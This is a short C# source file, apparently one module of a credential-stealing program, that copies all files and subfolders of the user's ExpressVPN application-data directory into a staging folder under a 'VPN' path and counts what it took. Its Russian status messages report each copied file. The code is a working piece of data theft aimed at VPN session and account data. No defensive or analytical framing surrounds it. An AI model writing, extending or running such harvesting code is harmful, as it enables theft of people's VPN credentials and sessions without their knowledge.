using System;
using System.IO;

namespace SHARP
{
    class ExpressVPN
    {
        public static void SaveFileSession(string head)
        {
            string sourceDirectory = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData) + "\\ExpressVPN"; ;

            string targetDirectory = head + "\\VPN\\ExpressVPN";

            if (!Directory.Exists(sourceDirectory))
            {
                Console.WriteLine("Исходная директория не существует.");
                return;
            }

            if (!Directory.Exists(targetDirectory))
            {
                Directory.CreateDirectory(targetDirectory);
            }
            string[] files = Directory.GetFiles(sourceDirectory);

            foreach (string file in files)
            {
                string fileName = Path.GetFileName(file);
                string destFile = Path.Combine(targetDirectory, fileName);
                File.Copy(file, destFile, true);
                Console.WriteLine($"Файл {fileName} скопирован успешно.");
                Counting.express++;

            }

            string[] subDirectories = Directory.GetDirectories(sourceDirectory);

            foreach (string subDirectory in subDirectories)
            {
                string subDirectoryName = Path.GetFileName(subDirectory);
                string targetSubDirectory = Path.Combine(targetDirectory, subDirectoryName);
                Directory.CreateDirectory(targetSubDirectory);
                Filemanager.CopyDirectory(subDirectory, targetSubDirectory);
                Counting.express++;
            }
        }
    }
}


